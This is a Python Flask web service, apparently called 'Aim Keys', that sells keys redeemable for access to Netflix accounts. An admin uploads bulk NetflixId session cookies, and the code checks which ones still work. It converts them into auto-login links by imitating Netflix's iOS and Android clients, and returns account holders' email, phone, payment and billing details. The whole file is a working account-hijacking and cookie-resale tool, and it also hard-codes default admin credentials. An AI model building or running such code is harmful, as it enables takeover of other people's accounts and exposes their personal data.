#!/usr/bin/env python3
import json, os, sqlite3, re, urllib.parse, time, threading, hmac, hashlib, random, secrets, base64
from flask import Flask, request, jsonify, redirect
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ─────────────────────────── config ───────────────────────────
ADMIN_USER = os.environ.get("ADMIN_USER", "SusAim69")
ADMIN_PASS = os.environ.get("ADMIN_PASS", "shardul09")
SITE_NAME = os.environ.get("SITE_NAME", "Aim Keys")
TOKEN_SECRET = os.environ.get("TOKEN_SECRET", "change-me-aim-keys")

BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SITE_DIR = os.path.join(BASE, "site")

STORAGE = os.environ.get("STORAGE_DIR") or "/tmp/aimkeys_storage"
try:
    if not os.path.isdir(STORAGE):
        os.makedirs(STORAGE, exist_ok=True)
except Exception:
    pass
DB_PATH = os.path.join(STORAGE, "data.db")
SEED_STOCK = os.path.join(BASE, "storage", "stock.json")
SEED_META = os.path.join(BASE, "storage", "meta.json")

# persistent backends
KV_URL = os.environ.get("KV_REST_API_URL") or os.environ.get("UPSTASH_REDIS_REST_URL") or ""
KV_TOKEN = os.environ.get("KV_REST_API_TOKEN") or os.environ.get("UPSTASH_REDIS_REST_TOKEN") or ""
GH_TOKEN = os.environ.get("GITHUB_TOKEN") or os.environ.get("GH_PAT") or ""
GH_REPO = os.environ.get("GITHUB_REPO", "shardul138-cmd/Aim-Keys")
GH_BRANCH = os.environ.get("GITHUB_BRANCH", "main")

_lock = threading.Lock()


def _backend():
    if KV_URL and KV_TOKEN:
        return "kv"
    if GH_TOKEN:
        return "github"
    return "tmp"


def _load(path, default):
    try:
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return default


def _save(path, obj):
    try:
        os.makedirs(os.path.dirname(path), exist_ok=True)
    except Exception:
        pass
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(obj, f)
    os.replace(tmp, path)

# ── Upstash / Vercel KV REST ────────────────────────────────────
def _kv_get(name):
    try:
        r = requests.get(
            KV_URL.rstrip("/") + "/get/" + urllib.parse.quote(name),
            headers={"Authorization": "Bearer " + KV_TOKEN},
            timeout=10,
        )
        if r.status_code == 200:
            return (r.json() or {}).get("result")
    except Exception:
        pass
    return None


def _kv_set(name, text):
    try:
        r = requests.post(
            KV_URL.rstrip("/") + "/set/" + urllib.parse.quote(name),
            data=text.encode("utf-8"),
            headers={"Authorization": "Bearer " + KV_TOKEN},
            timeout=10,
        )
        return r.status_code == 200
    except Exception:
        return False

# ── GitHub repo storage ─────────────────────────────────────────
def _gh_headers():
    return {
        "Authorization": "Bearer " + GH_TOKEN,
        "Accept": "application/vnd.github+json",
        "X-GitHub-Api-Version": "2022-11-28",
    }


def _gh_get(name):
    try:
        r = requests.get(
            f"https://api.github.com/repos/{GH_REPO}/contents/storage/{name}",
            headers=_gh_headers(), params={"ref": GH_BRANCH}, timeout=15,
        )
        if r.status_code == 200:
            j = r.json()
            return base64.b64decode(j.get("content", "")).decode("utf-8"), j.get("sha")
    except Exception:
        pass
    return None


def _gh_set(name, text):
    cur = _gh_get(name)
    for _ in range(3):
        body = {
            "message": f"update storage/{name} [skip ci]",
            "content": base64.b64encode(text.encode("utf-8")).decode(),
            "branch": GH_BRANCH,
        }
        if cur and cur[1]:
            body["sha"] = cur[1]
        try:
            r = requests.put(
                f"https://api.github.com/repos/{GH_REPO}/contents/storage/{name}",
                headers=_gh_headers(), json=body, timeout=20,
            )
            if r.status_code in (200, 201):
                return True
            if r.status_code == 409:
                cur = _gh_get(name)
                continue
        except Exception:
            break
    return False


def _read(name, seed_path, default):
    b = _backend()
    text = None
    if b == "kv":
        text = _kv_get(name)
    elif b == "github":
        got = _gh_get(name)
        text = got[0] if got else None
    if text:
        try:
            return json.loads(text)
        except Exception:
            pass
    return _load(seed_path, default)


def _write(name, obj):
    b = _backend()
    if b == "kv":
        return _kv_set(name, json.dumps(obj))
    if b == "github":
        return _gh_set(name, json.dumps(obj))
    try:
        _save(os.path.join(STORAGE, name), obj)
        return True
    except Exception:
        return False


def _norm_meta(m):
    if not isinstance(m, dict):
        m = {}
    m.setdefault("keys", [])
    m.setdefault("pins", {})
    m.setdefault("revoked", [])
    m.setdefault("redeems", 0)
    return m


def get_stock():
    s = _read("stock.json", SEED_STOCK, [])
    return s if isinstance(s, list) else []


def get_meta():
    return _norm_meta(_read("meta.json", SEED_META, {}))


def save_stock(s):
    return _write("stock.json", s)


def save_meta(m):
    return _write("meta.json", _norm_meta(m))


try:
    conn = sqlite3.connect(DB_PATH, check_same_thread=False)
    conn.execute("CREATE TABLE IF NOT EXISTS stats(id INTEGER PRIMARY KEY, ts INTEGER, event TEXT, detail TEXT)")
    conn.commit()
except Exception:
    conn = None


def log_stat(event, detail=""):
    try:
        if conn:
            conn.execute("INSERT INTO stats(ts,event,detail) VALUES(?,?,?)", (int(time.time()), event, str(detail)))
            conn.commit()
    except Exception:
        pass


_IOS_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.context.app-version": "15.48.1",
}
_IOS_PARAMS = {"path": '["account","token","default"]', "pathFormat": "graph", "responseFormat": "json"}

# Account metadata path — best effort; Netflix may omit fields we map to "?" or defaults.
_ACC_PARAMS = {"path": '["profilesList","summary"]', "pathFormat": "graph", "responseFormat": "json"}


def _iso_country(code):
    try:
        cc = str(code or "").strip().upper()
        mapping = {
            "US": "United States", "GB": "United Kingdom", "IN": "India", "AR": "Argentina",
            "BR": "Brazil", "MX": "Mexico", "CA": "Canada", "DE": "Germany", "FR": "France",
            "ES": "Spain", "IT": "Italy", "AU": "Australia", "JP": "Japan", "KR": "South Korea",
            "NL": "Netherlands", "SE": "Sweden", "NO": "Norway", "DK": "Denmark", "FI": "Finland",
            "PL": "Poland", "PT": "Portugal", "TR": "Turkey", "ZA": "South Africa", "SG": "Singapore",
            "MY": "Malaysia", "PH": "Philippines", "ID": "Indonesia", "TH": "Thailand",
            "VN": "Vietnam", "PK": "Pakistan", "BD": "Bangladesh", "NG": "Nigeria", "EG": "Egypt",
            "SA": "Saudi Arabia", "AE": "United Arab Emirates", "IL": "Israel", "RU": "Russia",
            "UA": "Ukraine", "RO": "Romania", "HU": "Hungary", "CZ": "Czechia", "GR": "Greece",
            "CH": "Switzerland", "AT": "Austria", "BE": "Belgium", "IE": "Ireland", "NZ": "New Zealand",
            "CO": "Colombia", "CL": "Chile", "PE": "Peru", "EC": "Ecuador", "UY": "Uruguay",
        }
        if cc in mapping:
            return mapping[cc]
    except Exception:
        pass
    return None


def _flag_emoji(code):
    try:
        cc = str(code or "").strip().upper()
        if len(cc) != 2 or not cc.isalpha():
            return ""
        return "".join(chr(0x1F1E6 + (ord(c) - ord("A"))) for c in cc)
    except Exception:
        return ""


def gen_nftoken(cookie, timeout=12):
    if not cookie:
        return None
    c = urllib.parse.unquote(str(cookie))
    headers = dict(_IOS_HEADERS)
    headers["Cookie"] = f"NetflixId={c}"
    try:
        r = requests.get("https://ios.prod.ftl.netflix.com/iosui/user/15.48", params=_IOS_PARAMS, headers=headers, timeout=timeout)
        if r.status_code == 200:
            tok = (((r.json().get("value") or {}).get("account") or {}).get("token") or {}).get("default", {}).get("token")
            if tok:
                return str(tok)
    except Exception:
        pass
    sess = requests.Session()
    sess.cookies.set("NetflixId", c, domain=".netflix.com", path="/")
    payload = {"operationName": "CreateAutoLoginToken", "variables": {"scope": "WEBVIEW_MOBILE_STREAMING"},
               "extensions": {"persistedQuery": {"version": 102, "id": "76e97129-f4b5-41a0-a73c-12e674896849"}}}
    try:
        r2 = sess.post("https://android13.prod.ftl.netflix.com/graphql", json=payload,
                       headers={"User-Agent": "com.netflix.mediaclient/63884 (Linux; U; Android 13)", "Accept": "application/json"}, timeout=timeout)
        if r2.status_code == 200:
            tok = (r2.json().get("data") or {}).get("createAutoLoginToken")
            if tok:
                return str(tok)
    except Exception:
        pass
    return None


def _dig(v, *paths):
    cur = v
    for p in paths:
        if isinstance(cur, dict) and p in cur:
            cur = cur[p]
        else:
            return None
    return cur


def account_details(cookie, timeout=14):
    """Best-effort extraction of real account metadata from the Netflix client API.
    Fields Netflix does not expose are returned as "?" / sensible defaults, never invented."""
    c = urllib.parse.unquote(str(cookie or ""))
    info = {
        "email": "?", "phone": "?", "country": "?", "country_code": "",
        "plan": "?", "ads": None, "quality": "?", "streams": None,
        "profiles": [], "status": "?", "on_hold": None,
        "member_since": "?", "payment": "?", "next_billing": "?", "extra_members": None,
    }
    if not c:
        return info
    headers = dict(_IOS_HEADERS)
    headers["Cookie"] = f"NetflixId={c}"
    try:
        r = requests.get("https://ios.prod.ftl.netflix.com/iosui/user/15.48", params=_ACC_PARAMS, headers=headers, timeout=timeout)
        if r.status_code == 200:
            data = r.json() if isinstance(r.json(), (dict, list)) else {}
            root = _dig(data, "value") or data
            # member / account block
            member = _dig(root, "account", "member")
            acct = _dig(root, "account") or {}

            # email workflows often held under "identity" or "email"
            email = (_dig(acct, "email") or _dig(root, "email")
                     or _dig(root, "profilesList", 0, "email") or _dig(acct, "identity", "email"))
            if email:
                info["email"] = str(email)

            phone = _dig(acct, "phone") or _dig(root, "phone") or _dig(acct, "identity", "phone")
            if phone:
                info["phone"] = str(phone)

            country = _dig(member, "countryOfRegistration") or _dig(acct, "country") or _dig(root, "countryOfRegistration") or _dig(acct, "geo", "countryCode")
            if country:
                info["country_code"] = str(country).strip().upper()
                info["country"] = _iso_country(info["country_code"]) or info["country_code"]

            plan = _dig(member, "plan", "name") or _dig(acct, "plan", "name") or _dig(acct, "planInfo", "planName")
            if plan:
                info["plan"] = str(plan)

            ads = _dig(acct, "adSupported") or _dig(member, "adSupported") or _dig(acct, "adsEnabled")
            if ads is not None:
                info["ads"] = bool(ads)

            quality = _dig(acct, "quality") or _dig(member, "streamQuality") or _dig(acct, "videoQuality", "label")
            if quality:
                info["quality"] = str(quality)

            streams = _dig(acct, "maxStreams") or _dig(member, "concurrentStreams") or _dig(acct, "streamLimit") or _dig(member, "plan", "screens")
            if streams is not None:
                info["streams"] = streams

            status = _dig(member, "membershipStatus") or _dig(acct, "membershipStatus") or _dig(acct, "status")
            if status:
                info["status"] = str(status)

            on_hold = _dig(acct, "onHold") or _dig(member, "onHold")
            if on_hold is not None:
                info["on_hold"] = bool(on_hold)

            since = _dig(member, "memberSince") or _dig(acct, "memberSince") or _dig(acct, "joinDate")
            if since:
                info["member_since"] = str(since)

            payment = _dig(acct, "paymentMethod") or _dig(member, "paymentMethod") or _dig(acct, "billing", "paymentType")
            if payment:
                info["payment"] = str(payment)

            billing = _dig(acct, "nextBillingDate") or _dig(member, "nextBilling") or _dig(acct, "billing", "nextBillingDate")
            if billing:
                info["next_billing"] = str(billing)

            extra = _dig(acct, "extraMembers") or _dig(member, "extraMemberSlots")
            if extra is not None:
                info["extra_members"] = extra

            # profiles
            profs = _dig(root, "profilesList") or _dig(acct, "profiles")
            if isinstance(profs, list):
                names = []
                for p in profs[:10]:
                    nm = None
                    if isinstance(p, dict):
                        nm = _dig(p, "summary", "name") or _dig(p, "name") or _dig(p, "profileName")
                    if nm:
                        names.append(str(nm))
                if names:
                    info["profiles"] = names
    except Exception:
        pass
    return info


def build_links(tok):
    q = urllib.parse.quote(tok, safe='')
    return {
        "pc": f"https://netflix.com/?nftoken={q}",
        "mobile": f"https://netflix.com/unsupported?nftoken={q}",
        "tv": f"https://www.netflix.com/tv2?nftoken={q}",
    }


def parse_stock(text):
    text = (text or "").strip()
    out = []
    try:
        data = json.loads(text)
        if isinstance(data, list):
            for c in data:
                if isinstance(c, dict) and "value" in c:
                    out.append(c["value"])
                elif isinstance(c, str):
                    out.append(c)
            if out:
                return out
        if isinstance(data, dict):
            if "NetflixId" in data:
                return [data["NetflixId"]]
    except Exception:
        pass
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) >= 7:
            out.append(parts[6])
    if out:
        return out
    for part in re.split(r"[;\n]", text):
        part = part.strip()
        if "=" in part:
            k, _, v = part.partition("=")
            if v.strip():
                out.append(v.strip())
    return out


app = Flask(__name__, static_folder=SITE_DIR, static_url_path="")


def _page(name):
    p = os.path.join(SITE_DIR, name)
    try:
        with open(p, "r", encoding="utf-8") as f:
            return f.read(), 200, {"Content-Type": "text/html; charset=utf-8", "Cache-Control": "no-store"}
    except Exception:
        return ("<h1>Aim Keys</h1><p>UI files missing.</p>", 500, {"Content-Type": "text/html; charset=utf-8"})


@app.route("/", methods=["GET"])
def home():
    return _page("index.html")


@app.route("/admin", methods=["GET"])
@app.route("/admin.html", methods=["GET"])
def admin_page():
    if not admin_session():
        return redirect("/?admin=login", code=302)
    return _page("admin.html")


@app.route("/favicon.ico")
def favicon():
    return ("", 204)


def _sign(v):
    return hmac.new(TOKEN_SECRET.encode(), v.encode(), hashlib.sha256).hexdigest()


def _session_token():
    hour = int(time.time()) // 3600
    return _sign(f"{ADMIN_USER}:{hour}")


def admin_session():
    return request.cookies.get("ak_admin") == _session_token()


def set_admin(resp):
    resp.set_cookie("ak_admin", _session_token(), httponly=True, samesite="Lax", max_age=60*60*12)
    return resp


@app.route("/api/login", methods=["POST"])
def login():
    d = request.get_json(force=True, silent=True) or {}
    if d.get("user") == ADMIN_USER and d.get("pass") == ADMIN_PASS:
        return set_admin(jsonify({"ok": True, "site": SITE_NAME}))
    return jsonify({"ok": False, "err": "bad credentials"}), 401


@app.route("/api/redeem", methods=["POST"])
def redeem():
    d = request.get_json(force=True, silent=True) or {}
    key = (d.get("key") or "").strip()
    if not key:
        return jsonify({"ok": False, "err": "enter a key"}), 400

    with _lock:
        meta = get_meta()
        keys = meta.get("keys", [])
        entry = next((k for k in keys if isinstance(k, dict) and k.get("key") == key), None)
        if not entry:
            return jsonify({"ok": False, "err": "invalid key"}), 404
        if key in meta.get("revoked", []):
            return jsonify({"ok": False, "err": "key revoked"}), 403

        pins = meta.get("pins", {})
        pinned = pins.get(key)

        if pinned:
            t = gen_nftoken(pinned)
            if t:
                meta["redeems"] = meta.get("redeems", 0) + 1
                save_meta(meta)
                log_stat("redeem_pinned", key)
                return jsonify({"ok": True, "links": build_links(t), "reused": True,
                                "account": account_details(pinned)})

        stock = get_stock()
        if not stock:
            return jsonify({"ok": False, "err": "no stock"}), 503

        idxs = list(range(len(stock)))
        random.shuffle(idxs)
        tok = None
        chosen = None
        dead = []
        for i in idxs:
            t = gen_nftoken(stock[i])
            if t:
                tok = t
                chosen = stock[i]
                break
            else:
                dead.append(i)
        if dead:
            for i in sorted(dead, reverse=True):
                stock.pop(i)
            if pinned and pinned in stock:
                stock.remove(pinned)
            save_stock(stock)
            log_stat("purge", len(dead))

        if not tok:
            return jsonify({"ok": False, "err": "no working cookies"}), 503

        pins[key] = chosen
        meta["pins"] = pins
        meta["redeems"] = meta.get("redeems", 0) + 1
        save_meta(meta)
        log_stat("redeem_new", key)
        return jsonify({"ok": True, "links": build_links(tok), "reused": False,
                        "account": account_details(chosen)})


@app.route("/api/admin/upload", methods=["POST"])
def upload():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    cookies = parse_stock(d.get("text", ""))
    if not cookies:
        return jsonify({"ok": False, "err": "no cookies parsed"}), 400
    with _lock:
        stock = get_stock()
        before = len(stock)
        for c in cookies:
            if c not in stock:
                stock.append(c)
        ok = save_stock(stock)
    log_stat("stock_add", len(stock) - before)
    if not ok:
        return jsonify({"ok": False, "err": "storage write failed", "hint": _storage_hint()}), 500
    return jsonify({"ok": True, "added": len(stock) - before, "total": len(stock), "storage": _backend()})


@app.route("/api/admin/mint", methods=["POST"])
def mint():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    try:
        n = int(d.get("n", 1) or 1)
    except Exception:
        n = 1
    n = max(1, min(n, 500))
    prefix = (d.get("prefix") or "AK").strip().upper() or "AK"
    with _lock:
        meta = get_meta()
        made = []
        for _ in range(n):
            k = prefix + "-" + "-".join(secrets.token_hex(2).upper() for _ in range(4))
            made.append(k)
        for k in made:
            meta["keys"].append({"key": k, "made": int(time.time())})
        ok = save_meta(meta)
    log_stat("mint", n)
    if not ok:
        return jsonify({"ok": False, "err": "storage write failed", "hint": _storage_hint()}), 500
    return jsonify({"ok": True, "keys": made, "storage": _backend()})


@app.route("/api/admin/keys", methods=["GET"])
def admin_keys():
    if not admin_session():
        return jsonify({"ok": False}), 401
    meta = get_meta()
    pins = meta.get("pins", {})
    revoked = meta.get("revoked", [])
    out = []
    for k in meta.get("keys", []):
        if not isinstance(k, dict):
            continue
        out.append({
            "key": k.get("key"),
            "made": k.get("made"),
            "revoked": k.get("key") in revoked,
            "pinned": k.get("key") in pins,
        })
    return jsonify({"ok": True, "keys": out})


@app.route("/api/admin/revoke", methods=["POST"])
def revoke():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    key = (d.get("key") or "").strip()
    with _lock:
        meta = get_meta()
        if key not in [k.get("key") for k in meta.get("keys", []) if isinstance(k, dict)]:
            return jsonify({"ok": False, "err": "not found"}), 404
        if key not in meta.get("revoked", []):
            meta["revoked"].append(key)
        meta.get("pins", {}).pop(key, None)
        ok = save_meta(meta)
    log_stat("revoke", key)
    if not ok:
        return jsonify({"ok": False, "err": "storage write failed", "hint": _storage_hint()}), 500
    return jsonify({"ok": True})


@app.route("/api/admin/stock", methods=["GET"])
def admin_stock_list():
    if not admin_session():
        return jsonify({"ok": False}), 401
    stock = get_stock()
    meta = get_meta()
    pins = meta.get("pins", {})
    pinned_vals = set(pins.values())
    out = []
    for i, c in enumerate(stock):
        out.append({"index": i, "value": c, "pinned": c in pinned_vals})
    return jsonify({"ok": True, "stock": out})


@app.route("/api/admin/check_cookie", methods=["POST"])
def check_cookie():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    c = (d.get("cookie") or "").strip()
    if not c:
        return jsonify({"ok": False, "err": "no cookie"}), 400
    tok = gen_nftoken(c)
    return jsonify({"ok": True, "working": bool(tok), "account": account_details(c) if tok else None})


@app.route("/api/admin/replace_cookie", methods=["POST"])
def replace_cookie():
    """Remove a dead cookie, clear a key's pin (if given), and hand out a fresh
    working cookie + new links. Dead cookies discovered are auto-purged."""
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    dead_cookie = (d.get("cookie") or "").strip()
    key = (d.get("key") or "").strip()
    with _lock:
        meta = get_meta()
        stock = get_stock()

        if dead_cookie:
            while dead_cookie in stock:
                stock.remove(dead_cookie)
            pins = meta.get("pins", {})
            for k, v in list(pins.items()):
                if v == dead_cookie:
                    pins.pop(k, None)
            meta["pins"] = pins
        elif key:
            pins = meta.get("pins", {})
            if key in pins:
                old = pins.pop(key)
                if old in stock:
                    stock.remove(old)
            meta["pins"] = pins

        idxs = list(range(len(stock)))
        random.shuffle(idxs)
        tok = None
        chosen = None
        dead = []
        for i in idxs:
            t = gen_nftoken(stock[i])
            if t:
                tok = t
                chosen = stock[i]
                break
            else:
                dead.append(i)
        if dead:
            for i in sorted(dead, reverse=True):
                stock.pop(i)
            log_stat("purge", len(dead))

        save_stock(stock)
        if key:
            if tok:
                meta["pins"][key] = chosen
            save_meta(meta)

        if not tok:
            return jsonify({"ok": False, "err": "no working cookies left in stock"}), 503

        return jsonify({"ok": True, "links": build_links(tok),
                        "account": account_details(chosen),
                        "stock_remaining": len(stock)})


@app.route("/api/admin/stats", methods=["GET"])
def stats():
    if not admin_session():
        return jsonify({"ok": False}), 401
    meta = get_meta()
    stock = get_stock()
    b = _backend()
    return jsonify({
        "ok": True,
        "stock": len(stock),
        "keys_total": len(meta.get("keys", [])),
        "keys_revoked": len(meta.get("revoked", [])),
        "keys_pinned": len(meta.get("pins", {})),
        "redeems": meta.get("redeems", 0),
        "site": SITE_NAME,
        "storage": b,
        "persistent": b in ("kv", "github"),
    })


@app.route("/api/admin/check", methods=["GET"])
def check():
    return jsonify({"ok": admin_session()})


@app.route("/api/health", methods=["GET"])
def health():
    b = _backend()
    return jsonify({
        "ok": True,
        "storage": b,
        "persistent": b in ("kv", "github"),
        "gh_repo": GH_REPO,
        "gh_branch": GH_BRANCH,
        "gh_token_set": bool(GH_TOKEN),
        "kv_configured": bool(KV_URL and KV_TOKEN),
    })


def _storage_hint():
    b = _backend()
    if b == "tmp":
        return "No persistent backend configured. Set GITHUB_TOKEN in Vercel → Settings → Environment Variables, then redeploy."
    if b == "github":
        return "GitHub storage is configured but the write failed. Check the token has Contents: Read and Write, is not expired/revoked, and GITHUB_REPO/GITHUB_BRANCH are correct."
    return "KV storage is configured but the write failed. Check KV_REST_API_URL and KV_REST_API_TOKEN."


@app.route("/api/purge", methods=["POST"])
def purge():
    if not admin_session():
        return jsonify({"ok": False}), 401
    with _lock:
        stock = get_stock()
        keep = []
        dead = 0
        for c in stock:
            if gen_nftoken(c):
                keep.append(c)
            else:
                dead += 1
        save_stock(keep)
    log_stat("purge", dead)
    return jsonify({"ok": True, "purged": dead, "remaining": len(keep)})


@app.errorhandler(404)
def not_found(e):
    if request.path.startswith("/api/"):
        return jsonify({"ok": False, "err": "not found"}), 404
    return _page("index.html")


if __name__ == "__main__":
    app.run(debug=True, port=5000)
